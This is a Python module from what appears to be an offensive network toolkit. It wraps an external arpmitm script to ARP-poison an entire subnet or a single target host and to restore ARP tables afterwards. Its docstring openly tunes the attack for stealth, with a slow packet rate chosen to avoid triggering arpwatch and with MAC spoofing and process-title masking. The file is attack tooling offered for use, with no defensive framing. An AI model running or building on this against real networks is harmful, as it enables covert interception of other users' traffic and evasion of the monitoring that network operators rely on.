"""
vectors.py — Network attack vectors (ARP poisoning, WPAD, etc.)

Stealth defaults
----------------
- poisonAll / poisonHost default to 15-second ARP intervals when no rate is
  supplied.  Lower values produce more traffic and trigger arpwatch faster.
- arpmitm.py handles MAC spoofing and process-title masking internally.
"""
import logging
import os
import subprocess

import sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from config import PACKAGES_DIR

logger = logging.getLogger(__name__)

_ARPMITM      = os.path.join(PACKAGES_DIR, "arpmitm", "arpmitm.py")
_DEFAULT_RATE = "15"   # seconds between ARP packets — conservative stealth default


class arpPoison:
    """ARP cache poisoning attack vector."""

    def poisonAll(self, args: str) -> int:
        """
        Poison every host on the subnet by broadcasting forged ARP replies.

        Args:
            args: Comma-separated "GATEWAY,ARPRATE" e.g. "10.0.0.1,15"
                  ARPRATE defaults to 15 if omitted.

        Returns:
            PID of the arpmitm process.
        """
        parts = [a.strip() for a in args.split(",")]
        gateway = parts[0]
        arprate = parts[1] if len(parts) > 1 and parts[1] else _DEFAULT_RATE
        logger.info(
            "ARP-poisoning entire subnet via gateway %s (rate=%ss)", gateway, arprate
        )
        process = subprocess.Popen(["python3", _ARPMITM, gateway, arprate])
        return process.pid

    def poisonHost(self, args: str) -> int:
        """
        Poison a single target host.

        Args:
            args: Comma-separated "TARGET_IP,GATEWAY,ARPRATE"
                  ARPRATE defaults to 15 if omitted.

        Returns:
            PID of the arpmitm process.
        """
        parts = [a.strip() for a in args.split(",")]
        if len(parts) < 2:
            raise ValueError("poisonHost expects 'TARGET_IP,GATEWAY[,ARPRATE]'")
        target_ip = parts[0]
        gateway   = parts[1]
        arprate   = parts[2] if len(parts) > 2 and parts[2] else _DEFAULT_RATE
        logger.info(
            "ARP-poisoning single host %s via gateway %s (rate=%ss)",
            target_ip, gateway, arprate,
        )
        process = subprocess.Popen(
            ["python3", _ARPMITM, "-s", target_ip, gateway, arprate]
        )
        return process.pid

    def rearpNetwork(self, args: str) -> int:
        """
        Restore the network's ARP tables (clean up after poisoning).

        Args:
            args: Gateway IP address string.

        Returns:
            PID of the rearp process.
        """
        gateway = args.strip()
        logger.info("Re-ARPing network, gateway=%s", gateway)
        process = subprocess.Popen(["python3", _ARPMITM, "-r", gateway])
        return process.pid
